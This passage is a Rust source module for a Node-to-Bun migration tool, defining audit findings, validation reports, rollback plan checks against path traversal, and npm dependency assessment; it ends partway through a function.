//! Migration admission/progression controls.
//!
//! This module hosts deterministic migration policy gates used to decide
//! whether topology risk deltas are acceptable before and during rollout.

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::fmt::Write as _;
use std::fs::File;
#[cfg(any(test, not(target_os = "linux")))]
use std::io::Write as _;
use std::io::{self, Read};
use std::path::{Path, PathBuf};
#[cfg(not(target_os = "linux"))]
use std::process::{Child, Stdio};
use std::process::{Command, Output};
#[cfg(not(target_os = "linux"))]
use std::sync::mpsc::{self, Receiver};
#[cfg(not(target_os = "linux"))]
use std::thread;
use std::time::{Duration, Instant};

mod builtin_inventory;
pub(crate) mod module_specifiers;
mod smoke_bin;
mod smoke_directory;
mod smoke_script;
mod smoke_sequence;
mod smoke_words;

use smoke_words::{
    PackageScriptRuntime, PackageScriptShellToken, PackageScriptShellTokenKind, is_script_operand,
    package_script_runtime_from_word, parse_migration_smoke_invocation,
    tokenize_package_script_command,
};

pub use builtin_inventory::{BuiltinInventory, BuiltinUsage};
pub use smoke_sequence::StepReceipt as MigrationRuntimeSmokeStepReceipt;

#[cfg(all(unix, not(target_os = "linux")))]
use std::os::unix::process::CommandExt;

#[cfg(target_os = "linux")]
pub(crate) mod smoke_supervisor;

#[cfg(target_os = "linux")]
pub mod validation_suite;

#[cfg(target_os = "linux")]
pub mod dependency_admission;

/// Linux recoverable installation primitives shared with the standalone migration
/// operator. Callers own candidate validation and explicit installation approval;
/// a transaction receipt records local recovery history, not validation evidence.
/// The public request type also supports [`rollback::inspect_request`].
#[cfg(target_os = "linux")]
pub mod rewrite_transaction;

#[cfg(target_os = "linux")]
pub use rewrite_transaction::rollback;

#[cfg(target_os = "linux")]
pub mod verified_rewrite;

pub mod rollout;
pub use rollout::cohort::attestation as report_attestation;

/// Maximum allowed file size for migration operations to prevent DoS via parser bombs.
/// External package.json, source files, etc. could be maliciously crafted as large files.
/// 10MB should be more than sufficient for any reasonable package manifest or source file.
const MAX_MIGRATION_FILE_BYTES: u64 = 10 << 20; // 10 MiB

/// Read file with size limits to prevent DoS via oversized files.
fn read_file_bounded(path: &Path) -> Result<String, io::Error> {
    // Open file and check size atomically to prevent TOCTOU file swapping
    let mut file = File::open(path)?;
    let metadata = file.metadata()?;
    if metadata.len() > MAX_MIGRATION_FILE_BYTES {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!(
                "Migration file too large: {} bytes (limit: {} bytes)",
                metadata.len(),
                MAX_MIGRATION_FILE_BYTES
            ),
        ));
    }
    let mut content = String::new();
    file.read_to_string(&mut content)?;
    Ok(content)
}

#[cfg(any(test, feature = "admin-tools"))]
#[allow(dead_code)]
pub mod bpet_migration_gate;
#[cfg(any(test, feature = "admin-tools"))]
#[allow(dead_code)]
pub mod dgis_migration_gate;
#[cfg(any(test, feature = "admin-tools"))]
#[allow(dead_code)]
pub mod rewrite_suggestion_engine;

#[cfg(test)]
pub mod migration_protocol_conformance_tests;

const MAX_FINDINGS_PER_CATEGORY: usize = 16;
const MAX_PROJECT_FILES: usize = 100_000;
const MAX_PENDING_DIRS: usize = 10_000;
const MAX_TOTAL_FINDINGS: usize = 1_000;
const MODULE_GRAPH_TIMEOUT: Duration = Duration::from_secs(2);
const MIGRATION_SOURCE_EXTENSIONS: &[&str] =
    &["js", "mjs", "cjs", "jsx", "ts", "mts", "cts", "tsx"];
const MIGRATION_BACKUP_DIR: &str = ".migrate-backup";
const MIGRATION_VALIDATE_RUNTIME_TIMEOUT: Duration =
    crate::config::timeouts::MIGRATION_VALIDATE_RUNTIME_TIMEOUT;
const MIGRATION_RUNTIME_SMOKE_STDOUT_FIELD: &[u8] = b"stdout";
const MIGRATION_RUNTIME_SMOKE_STDERR_FIELD: &[u8] = b"stderr";
const MIGRATION_RUNTIME_PIPE_DRAIN_TIMEOUT: Duration =
    crate::config::timeouts::MIGRATION_RUNTIME_PIPE_DRAIN_TIMEOUT;
#[cfg(not(target_os = "linux"))]
const MIGRATION_RUNTIME_PROCESS_KILL_GRACE: Duration =
    crate::config::timeouts::MIGRATION_RUNTIME_PROCESS_KILL_GRACE;

/// Push item to vector with capacity bounds checking to prevent memory exhaustion.
fn push_bounded<T>(vec: &mut Vec<T>, item: T, max_cap: usize) {
    if max_cap == 0 {
        vec.clear();
        return;
    }
    if vec.len() >= max_cap {
        let overflow = vec.len().saturating_sub(max_cap).saturating_add(1);
        vec.drain(0..overflow.min(vec.len()));
    }
    vec.push(item);
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum AuditOutputFormat {
    Json,
    Text,
    Sarif,
}

impl AuditOutputFormat {
    pub fn parse(raw: &str) -> Result<Self, String> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "json" => Ok(Self::Json),
            "text" => Ok(Self::Text),
            "sarif" => Ok(Self::Sarif),
            other => Err(format!(
                "unsupported migrate audit format `{other}`; expected one of: json, text, sarif"
            )),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ValidateOutputFormat {
    Json,
    Text,
}

impl ValidateOutputFormat {
    pub fn parse(raw: &str) -> Result<Self, String> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "json" => Ok(Self::Json),
            "text" => Ok(Self::Text),
            other => Err(format!(
                "unsupported migrate validate format `{other}`; expected one of: json, text"
            )),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, PartialOrd, Ord)]
#[serde(rename_all = "snake_case")]
pub enum MigrationSeverity {
    Info,
    Low,
    Medium,
    High,
}

impl MigrationSeverity {
    const fn rank(self) -> u8 {
        match self {
            Self::High => 4,
            Self::Medium => 3,
            Self::Low => 2,
            Self::Info => 1,
        }
    }

    const fn as_sarif_level(self) -> &'static str {
        match self {
            Self::High => "error",
            Self::Medium | Self::Low => "warning",
            Self::Info => "note",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, PartialOrd, Ord)]
#[serde(rename_all = "snake_case")]
pub enum MigrationCategory {
    Project,
    Dependencies,
    Scripts,
    Runtime,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationAuditFinding {
    pub id: String,
    pub category: MigrationCategory,
    pub severity: MigrationSeverity,
    pub message: String,
    pub path: Option<String>,
    pub recommendation: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationAuditSummary {
    pub files_scanned: usize,
    pub js_files: usize,
    pub ts_files: usize,
    pub package_manifests: usize,
    pub risky_scripts: usize,
    pub lockfiles: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationAuditReport {
    pub schema_version: String,
    pub project_path: String,
    pub generated_at_utc: String,
    pub summary: MigrationAuditSummary,
    pub findings: Vec<MigrationAuditFinding>,
    /// Captured npm metadata for the selected project and its workspaces.
    /// Paths are relative to project_path, including a nested selected project.
    #[cfg(target_os = "linux")]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dependency_admission: Option<dependency_admission::DependencyAdmission>,
    /// Diagnostic capture/format failure, never permission to execute.
    #[cfg(target_os = "linux")]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dependency_admission_error: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, PartialOrd, Ord)]
#[serde(rename_all = "snake_case")]
pub enum MigrationRewriteAction {
    PinNodeEngine,
    RewritePackageScript,
    RewriteCommonJsRequire,
    RewriteEsmImport,
    ModuleGraphDiscovery,
    ManualModuleReview,
    ManualScriptReview,
    ManifestReadError,
    ManifestParseError,
    NoPackageManifest,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationRewriteEntry {
    pub id: String,
    pub path: Option<String>,
    pub action: MigrationRewriteAction,
    pub detail: String,
    pub applied: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationRollbackEntry {
    pub path: String,
    pub original_content: String,
    pub rewritten_content: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationRewriteReport {
    pub schema_version: String,
    pub project_path: String,
    pub generated_at_utc: String,
    pub apply_mode: bool,
    pub package_manifests_scanned: usize,
    pub rewrites_planned: usize,
    pub rewrites_applied: usize,
    pub manual_review_items: usize,
    pub entries: Vec<MigrationRewriteEntry>,
    pub rollback_entries: Vec<MigrationRollbackEntry>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationRollbackPlan {
    pub schema_version: String,
    pub project_path: String,
    pub generated_at_utc: String,
    pub apply_mode: bool,
    pub entry_count: usize,
    pub entries: Vec<MigrationRollbackEntry>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationRollbackValidationPolicy {
    pub max_entries: usize,
    pub max_content_bytes_per_entry: usize,
    pub allow_absolute_paths: bool,
}

impl Default for MigrationRollbackValidationPolicy {
    fn default() -> Self {
        Self {
            max_entries: MAX_TOTAL_FINDINGS,
            max_content_bytes_per_entry: 1024 * 1024,
            allow_absolute_paths: false,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, thiserror::Error)]
pub enum MigrationRollbackValidationError {
    #[error("unsupported migration rollback schema version `{found}`")]
    UnsupportedSchemaVersion { found: String },
    #[error("migration rollback entry_count mismatch: declared={declared} actual={actual}")]
    EntryCountMismatch { declared: usize, actual: usize },
    #[error("migration rollback entry count {actual} exceeds policy limit {max}")]
    TooManyEntries { actual: usize, max: usize },
    #[error("migration rollback entry {index} has an empty path")]
    EmptyPath { index: usize },
    #[error("migration rollback entry {index} uses an absolute path: {path}")]
    AbsolutePath { index: usize, path: String },
    #[error("migration rollback entry {index} contains unsafe path separator: {path}")]
    UnsafePathSeparator { index: usize, path: String },
    #[error("migration rollback entry {index} contains parent traversal: {path}")]
    ParentTraversal { index: usize, path: String },
    #[error(
        "migration rollback entry {index} content bytes {content_bytes} exceed policy limit {max}"
    )]
    EntryContentTooLarge {
        index: usize,
        content_bytes: usize,
        max: usize,
    },
}

#[must_use]
pub fn default_rollback_validation_policy() -> MigrationRollbackValidationPolicy {
    MigrationRollbackValidationPolicy::default()
}

pub fn validate_rollback_plan(
    plan: &MigrationRollbackPlan,
    policy: &MigrationRollbackValidationPolicy,
) -> Result<(), MigrationRollbackValidationError> {
    if plan.schema_version != "1.0.0" {
        return Err(MigrationRollbackValidationError::UnsupportedSchemaVersion {
            found: plan.schema_version.clone(),
        });
    }

    if plan.entry_count != plan.entries.len() {
        return Err(MigrationRollbackValidationError::EntryCountMismatch {
            declared: plan.entry_count,
            actual: plan.entries.len(),
        });
    }

    if plan.entries.len() > policy.max_entries {
        return Err(MigrationRollbackValidationError::TooManyEntries {
            actual: plan.entries.len(),
            max: policy.max_entries,
        });
    }

    for (index, entry) in plan.entries.iter().enumerate() {
        validate_rollback_entry(index, entry, policy)?;
    }

    Ok(())
}

fn validate_rollback_entry(
    index: usize,
    entry: &MigrationRollbackEntry,
    policy: &MigrationRollbackValidationPolicy,
) -> Result<(), MigrationRollbackValidationError> {
    if entry.path.trim().is_empty() {
        return Err(MigrationRollbackValidationError::EmptyPath { index });
    }

    if !policy.allow_absolute_paths && rollback_path_is_absolute(&entry.path) {
        return Err(MigrationRollbackValidationError::AbsolutePath {
            index,
            path: entry.path.clone(),
        });
    }

    if rollback_path_has_unsafe_separator(&entry.path) {
        return Err(MigrationRollbackValidationError::UnsafePathSeparator {
            index,
            path: entry.path.clone(),
        });
    }

    if rollback_path_has_parent_traversal(&entry.path) {
        return Err(MigrationRollbackValidationError::ParentTraversal {
            index,
            path: entry.path.clone(),
        });
    }

    let content_bytes = entry
        .original_content
        .len()
        .saturating_add(entry.rewritten_content.len());
    if content_bytes > policy.max_content_bytes_per_entry {
        return Err(MigrationRollbackValidationError::EntryContentTooLarge {
            index,
            content_bytes,
            max: policy.max_content_bytes_per_entry,
        });
    }

    Ok(())
}

fn rollback_path_is_absolute(path: &str) -> bool {
    Path::new(path).is_absolute()
        || path.starts_with('\\')
        || path
            .as_bytes()
            .get(1)
            .is_some_and(|separator| *separator == b':')
}

fn rollback_path_has_unsafe_separator(path: &str) -> bool {
    path.contains('\\')
}

fn rollback_path_has_parent_traversal(path: &str) -> bool {
    path.split(['/', '\\']).any(|segment| segment == "..")
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MigrationValidateStatus {
    Pass,
    Fail,
}

impl MigrationValidateStatus {
    const fn as_str(self) -> &'static str {
        match self {
            Self::Pass => "PASS",
            Self::Fail => "FAIL",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationValidationCheck {
    pub id: String,
    pub passed: bool,
    pub message: String,
    pub remediation: Option<String>,
}

/// Policy selected by the operator for a migration validation invocation.
/// Static inspection never resolves or starts a runtime, even when the policy
/// requires lockstep before a migration can be considered runtime-validated.
#[derive(Debug, Clone, Copy, Default)]
pub struct MigrationValidationOptions<'a> {
    pub static_only: bool,
    pub require_lockstep_validation: bool,
    /// An independently selected Bun executable. When absent, required
    /// lockstep searches only absolute PATH entries outside the project.
    pub bun_executable: Option<&'a Path>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationValidateReport {
    pub schema_version: String,
    pub project_path: String,
    pub generated_at_utc: String,
    pub status: MigrationValidateStatus,
    /// Requested inspection scope, not an assertion that execution succeeded.
    /// Historical reports without a scope remain unknown (the empty string).
    #[serde(default)]
    pub validation_scope: String,
    #[serde(default)]
    pub lockstep_required: bool,
    /// Every selected case produced all three runtime observations. A measured
    /// divergence can set this true while validation correctly remains FAIL.
    #[serde(default)]
    pub lockstep_performed: bool,
    pub checks: Vec<MigrationValidationCheck>,
    pub blocking_findings: Vec<MigrationAuditFinding>,
    pub warning_findings: Vec<MigrationAuditFinding>,
    /// Successful native smoke evidence. Multi-step receipts bind each
    /// command and native receipt; this does not assert Node/Bun equivalence.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub runtime_smoke: Option<MigrationRuntimeSmokeReceipt>,
    #[cfg(target_os = "linux")]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dependency_admission: Option<dependency_admission::DependencyAdmission>,
    #[cfg(target_os = "linux")]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dependency_admission_error: Option<String>,
    /// Captured project tests compared against Node, when present on Linux.
    /// Absent in static-only and single-entrypoint smoke reports.
    #[cfg(target_os = "linux")]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub test_suite: Option<validation_suite::SuiteReport>,
    /// Genuine Node/Bun/native evidence, never a projection of a paired suite.
    #[cfg(target_os = "linux")]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub lockstep_suite: Option<validation_suite::product_oracle::ProductReport>,
}

impl MigrationValidateReport {
    #[must_use]
    pub const fn is_pass(&self) -> bool {
        matches!(self.status, MigrationValidateStatus::Pass)
    }

    /// A static PASS is useful inspection, not a runtime rollout prerequisite.
    #[must_use]
    pub fn runtime_validation_passed(&self) -> bool {
        self.is_pass()
            && self.validation_scope == "runtime"
            && (!self.lockstep_required || self.lockstep_performed)
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum OneCommandMigrationReportFormat {
    Json,
    Html,
}

impl OneCommandMigrationReportFormat {
    pub fn parse(raw: &str) -> Result<Self, String> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "json" => Ok(Self::Json),
            "html" => Ok(Self::Html),
            other => Err(format!(
                "unsupported migrate-report format `{other}`; expected one of: json, html"
            )),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationReportExecutiveSummary {
    pub recommendation: String,
    pub go_no_go: String,
    pub risk_score: u8,
    pub confidence_score: u8,
    pub high_findings: usize,
    pub blocking_validation_checks: usize,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationReportApiInventory {
    pub files_scanned: usize,
    pub js_files: usize,
    pub ts_files: usize,
    pub package_manifests: usize,
    pub lockfiles: Vec<String>,
    /// Static Node builtin load sites in non-declaration project sources.
    /// Historical reports predate the source scan.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub builtin_inventory: Option<BuiltinInventory>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationReportRiskAssessment {
    pub risk_score: u8,
    pub high_findings: usize,
    pub medium_findings: usize,
    pub low_findings: usize,
    pub info_findings: usize,
    pub manual_review_items: usize,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationReportRolloutPhase {
    pub name: String,
    pub status: String,
    pub gate: String,
    pub evidence_refs: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationReportRolloutPlan {
    pub phases: Vec<MigrationReportRolloutPhase>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationReportConfidence {
    pub score: u8,
    pub uncertainty_band: String,
    pub factors: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct OneCommandMigrationReport {
    pub schema_version: String,
    pub project_path: String,
    pub generated_at_utc: String,
    pub executive_summary: MigrationReportExecutiveSummary,
    pub api_inventory: MigrationReportApiInventory,
    pub risk_assessment: MigrationReportRiskAssessment,
    pub rewrite_suggestions: MigrationRewriteReport,
    pub validation: MigrationValidateReport,
    pub rollout_plan: MigrationReportRolloutPlan,
    pub confidence: MigrationReportConfidence,
    pub audit: MigrationAuditReport,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationRuntimeSmokeReceipt {
    pub schema_version: String,
    pub runtime: String,
    pub target: String,
    pub exit_code: i32,
    /// v1 hashes the native stream. v2 hashes the ordered step stream hashes
    /// under a separate sequence domain, not concatenated JSON stdout.
    pub stdout_sha256: String,
    pub stderr_sha256: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub steps: Vec<MigrationRuntimeSmokeStepReceipt>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct MigrationRuntimeSmokeTarget {
    working_dir: PathBuf,
    entry_path: PathBuf,
    invocation: SmokeInvocation,
    guest_args: Vec<String>,
    display: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum SmokeInvocation {
    File,
    PackageBin(String),
    Directory(String),
}

#[derive(Debug, Clone)]
enum PlannedSmokeStep {
    Resolved(MigrationRuntimeSmokeTarget),
    Script(smoke_script::ScriptTarget),
}

#[derive(Debug, Clone)]
struct MigrationRuntimeSmokePlan {
    project_root: PathBuf,
    working_dir: PathBuf,
    manifest_path: Option<PathBuf>,
    manifest_display: String,
    script_guard: Option<serde_json::Value>,
    steps: Vec<PlannedSmokeStep>,
}

impl MigrationRuntimeSmokePlan {
    fn single(target: MigrationRuntimeSmokeTarget) -> Self {
        Self {
            project_root: target.working_dir.clone(),
            working_dir: target.working_dir.clone(),
            manifest_path: None,
            manifest_display: String::new(),
            script_guard: None,
            steps: vec![PlannedSmokeStep::Resolved(target)],
        }
    }

    fn resolve_step(&self, step: &PlannedSmokeStep) -> anyhow::Result<MigrationRuntimeSmokeTarget> {
        let PlannedSmokeStep::Script(script) = step else {
            let PlannedSmokeStep::Resolved(target) = step else {
                unreachable!()
            };
            return Ok(target.clone());
        };
        let mut target = if smoke_directory::explicit(&script.entry_path) {
            let selected = smoke_directory::resolve(&self.working_dir, &script.entry_path)?;
            MigrationRuntimeSmokeTarget {
                working_dir: self.working_dir.clone(),
                display: format!(
                    "{}:{} -> {}",
                    self.manifest_display,
                    script.label,
                    relative_display(&self.project_root, &selected)
                ),
                entry_path: selected,
                invocation: SmokeInvocation::Directory(script.entry_path.clone()),
                guest_args: Vec::new(),
            }
        } else {
            build_runtime_smoke_target(&self.project_root, &self.working_dir,
                &self.manifest_display, &script.label, &script.entry_path)
                .ok_or_else(|| anyhow::anyhow!(
                    "runtime smoke {} entry {} is missing or is not a contained runnable source file; refusing a different fallback entrypoint",
                    script.label, script.entry_path,
                ))?
        };
        target.guest_args.clone_from(&script.arguments);
        Ok(target)
    }

    fn check_script_guard(&self) -> anyhow::Result<()> {
        if let (Some(path), Some(expected)) = (&self.manifest_path, &self.script_guard) {
            anyhow::ensure!(
                std::fs::canonicalize(path)? == *path && path.is_file(),
                "selected smoke manifest moved or became an alias during execution"
            );
            let manifest = smoke_sequence::read_regular_json(path, "selected smoke manifest")?;
            anyhow::ensure!(
                manifest.get("scripts") == Some(expected),
                "package scripts or lifecycle hooks changed after smoke planning; later commands were not executed"
            );
        }
        Ok(())
    }

    /// Lexical scopes remain meaningful before generated entrypoints exist.
    /// Existing contained aliases also retain their original resolved scope.
    #[cfg(target_os = "linux")]
    fn scope_directories(&self) -> anyhow::Result<Vec<PathBuf>> {
        let mut directories = BTreeSet::new();
        for step in &self.steps {
            let (path, directory_operand) = match step {
                PlannedSmokeStep::Resolved(target) => (target.entry_path.clone(), false),
                PlannedSmokeStep::Script(script) => (
                    self.working_dir.join(&script.entry_path),
                    smoke_directory::explicit(&script.entry_path),
                ),
            };
            let normalized: PathBuf = path.components().collect();
            let directory = if directory_operand {
                normalized.as_path()
            } else {
                normalized
                    .parent()
                    .ok_or_else(|| anyhow::anyhow!("smoke entry has no parent"))?
            };
            directories.insert(directory.strip_prefix(&self.project_root)?.to_owned());
            if !directory_operand
                && let Ok(resolved) = path.canonicalize()
                && resolved.starts_with(&self.project_root)
                && let Some(parent) = resolved.parent()
            {
                directories.insert(parent.strip_prefix(&self.project_root)?.to_owned());
            }
            // A missing leaf can still have a contained symlink ancestor.
            // Retain that physical ancestry now, before the generator runs.
            for ancestor in directory.ancestors() {
                match ancestor.canonicalize() {
                    Ok(resolved) => {
                        anyhow::ensure!(
                            resolved.starts_with(&self.project_root) && resolved.is_dir(),
                            "planned smoke scope escapes its project or has a non-directory ancestor"
                        );
                        let future = resolved.join(directory.strip_prefix(ancestor)?);
                        directories.insert(future.strip_prefix(&self.project_root)?.to_owned());
                        break;
                    }
                    Err(error) if error.kind() == io::ErrorKind::NotFound => {}
                    Err(error) => return Err(error.into()),
                }
            }
        }
        Ok(directories.into_iter().collect())
    }
}

#[cfg(not(target_os = "linux"))]
struct RuntimeSmokePipeReader {
    label: &'static str,
    receiver: Receiver<io::Result<Vec<u8>>>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ScriptFindingKind {
    Risky,
    MissingNodeEngine,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct PackageScriptRewrite {
    script_name: String,
    entrypoints: Vec<(PackageScriptRuntime, String)>,
    original_command: String,
    rewritten_command: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct PackageScriptCommandMatch {
    runtime: PackageScriptRuntime,
    entry_path: String,
    replacement: Option<(usize, usize, String)>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum SourceModuleFormat {
    CommonJs,
    Esm,
    TypelessJs,
}

fn ensure_migration_project_path(project_path: &Path, operation: &str) -> anyhow::Result<()> {
    if !project_path.exists() {
        anyhow::bail!(
            "migration {operation} target does not exist: {}",
            project_path.display()
        );
    }
    if !project_path.is_dir() {
        anyhow::bail!(
            "migration {operation} target must be a directory: {}",
            project_path.display()
        );
    }
    Ok(())
}

pub fn run_audit(project_path: &Path) -> anyhow::Result<MigrationAuditReport> {
    collect_project_audit(project_path, None)?.into_report(project_path)
}

/// Keep the source findings independent of the dependency evidence until the
/// inspection scope is known. Only the dependency report can settle its own
/// findings, and only after an installation was captured and assessed.
#[derive(Clone)]
struct ProjectAudit {
    summary: MigrationAuditSummary,
    findings: Vec<MigrationAuditFinding>,
    #[cfg(target_os = "linux")]
    dependency_admission: Option<dependency_admission::DependencyAdmission>,
    #[cfg(target_os = "linux")]
    dependency_admission_error: Option<String>,
}

fn collect_project_audit(
    project_path: &Path,
    staged_deadline: Option<std::time::Instant>,
) -> anyhow::Result<ProjectAudit> {
    ensure_migration_project_path(project_path, "audit")?;
    #[cfg(not(target_os = "linux"))]
    let _ = staged_deadline;

    let files: Vec<PathBuf> = collect_project_files(project_path)?;
    let mut findings = Vec::new();
    let mut summary = MigrationAuditSummary {
        files_scanned: 0,
        js_files: 0,
        ts_files: 0,
        package_manifests: 0,
        risky_scripts: 0,
        lockfiles: Vec::new(),
    };
    let mut lockfiles = BTreeSet::new();
    let mut scripts_flagged = 0_usize;
    let mut engine_gaps = 0_usize;

    for path in files {
        summary.files_scanned = summary.files_scanned.saturating_add(1);
        let relative_path = relative_display(project_path, &path);

        if let Some(name) = path.file_name().and_then(std::ffi::OsStr::to_str) {
            if is_lockfile(name) {
                lockfiles.insert(relative_path.clone());
            }
            if name == "package.json" {
                summary.package_manifests = summary.package_manifests.saturating_add(1);
                inspect_package_manifest(
                    &path,
                    &relative_path,
                    &mut findings,
                    &mut scripts_flagged,
                    &mut engine_gaps,
                )?;
            }
        }

        if let Some(ext) = path.extension().and_then(std::ffi::OsStr::to_str) {
            match ext.to_ascii_lowercase().as_str() {
                "js" | "cjs" | "mjs" | "jsx" => {
                    summary.js_files = summary.js_files.saturating_add(1)
                }
                "ts" | "tsx" | "mts" | "cts" => {
                    summary.ts_files = summary.ts_files.saturating_add(1)
                }
                _ => {}
            }
        }
    }

    summary.risky_scripts = scripts_flagged;
    summary.lockfiles = lockfiles.into_iter().collect();
    append_summary_findings(&summary, engine_gaps, &mut findings)?;
    #[cfg(target_os = "linux")]
    let (dependency_admission, dependency_admission_error) = if summary.package_manifests == 0 {
        (None, None)
    } else {
        audit_project_dependencies(project_path, &mut findings, staged_deadline)?
    };
    Ok(ProjectAudit {
        summary,
        findings,
        #[cfg(target_os = "linux")]
        dependency_admission,
        #[cfg(target_os = "linux")]
        dependency_admission_error,
    })
}

impl ProjectAudit {
    fn into_report(mut self, project_path: &Path) -> anyhow::Result<MigrationAuditReport> {
        #[cfg(target_os = "linux")]
        if let Some(report) = &self.dependency_admission {
            append_dependency_findings(&mut self.findings, report)?;
        }
        sort_and_assign_ids(&mut self.findings);
        Ok(MigrationAuditReport {
            schema_version: "1.0.0".to_string(),
            project_path: project_path.to_string_lossy().replace('\\', "/"),
            generated_at_utc: chrono::Utc::now().to_rfc3339(),
            summary: self.summary,
            findings: self.findings,
            #[cfg(target_os = "linux")]
            dependency_admission: self.dependency_admission,
            #[cfg(target_os = "linux")]
            dependency_admission_error: self.dependency_admission_error,
        })
    }
}

/// A checked-rewrite caller can supply the deadline of an already private
/// stage. Ordinary audits use metadata only. Neither mode runs package code.
#[cfg(target_os = "linux")]
fn audit_project_dependencies(
    project_path: &Path,
    findings: &mut Vec<MigrationAuditFinding>,
    staged_deadline: Option<std::time::Instant>,
) -> anyhow::Result<(
    Option<dependency_admission::DependencyAdmission>,
    Option<String>,
)> {
    use anyhow::Context as _;

    let inspection = (|| -> anyhow::Result<dependency_admission::DependencyAdmission> {
        let project = project_path.canonicalize()?;
        let manifest = select_smoke_package_manifest(&project)?;
        let manifest =
            canonicalize_project_package_manifest_path(&project, &manifest, "dependency audit")?;
        let package_root = manifest
            .parent()
            .context("package manifest has no parent")?;
        let mut report = if let Some(deadline) = staged_deadline {
            dependency_admission::inspect_for_execution(package_root, deadline)?
        } else {
            dependency_admission::inspect(
                package_root,
                std::time::Instant::now() + Duration::from_secs(30),
            )?
        };
        let prefix = relative_display(&project, package_root);
        prefix_dependency_paths(&mut report, &prefix);
        Ok(report)
    })();

    match inspection {
        Ok(report) => Ok((Some(report), None)),
        Err(error) => {
            let error = format!("{error:#}");
            push_audit_finding(findings, MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Dependencies,
                severity: MigrationSeverity::High,
                message: format!("npm dependency metadata could not be assessed: {error}"),
                path: None,
                recommendation: Some(
                    "Select one project directory and repair its npm manifest/lockfile metadata. Audit remains diagnostic; incomplete capture cannot authorize migration validation.".into()
                ),
            })?;
            Ok((None, Some(error)))
        }
    }
}

#[cfg(target_os = "linux")]
fn prefix_dependency_paths(report: &mut dependency_admission::DependencyAdmission, prefix: &str) {
    if !prefix.is_empty() {
        for input in &mut report.inputs {
            input.path = format!("{prefix}/{}", input.path);
        }
        for finding in &mut report.findings {
            finding.source = format!("{prefix}/{}", finding.source);
            if let Some(path) = &mut finding.package_path {
                *path = format!("{prefix}/{path}");
            }
        }
        for omitted in &mut report.omitted_optional_dependencies {
            omitted.package_path = format!("{prefix}/{}", omitted.package_path);
            omitted.absent_path = format!("{prefix}/{}", omitted.absent_path);
            for finding in &mut omitted.findings {
                finding.source = format!("{prefix}/{}", finding.source);
                if let Some(path) = &mut finding.package_path {
                    *path = format!("{prefix}/{path}");
                }
            }
        }
    }
}

#[cfg(target_os = "linux")]
fn append_dependency_findings(
    findings: &mut Vec<MigrationAuditFinding>,
    report: &dependency_admission::DependencyAdmission,
) -> anyhow::Result<()> {
    anyhow::ensure!(
        report.findings.len() <= MAX_TOTAL_FINDINGS.saturating_sub(findings.len()),
        "combined migration audit exceeds its complete-report finding limit; select a smaller project"
    );
    for finding in &report.findings {
        findings.push(MigrationAuditFinding {
            id: String::new(),
            category: MigrationCategory::Dependencies,
            severity: MigrationSeverity::High,
            message: format!(
                "npm dependency review [{}]: package={} installed_as={} location={} version_or_request={}; {}",
                finding.code,
                finding.package,
                finding.installed_as,
                finding.package_path.as_deref().unwrap_or("(declaration)"),
                finding.version.as_deref().unwrap_or("(unrecorded)"),
                finding.detail
            ),
            path: Some(
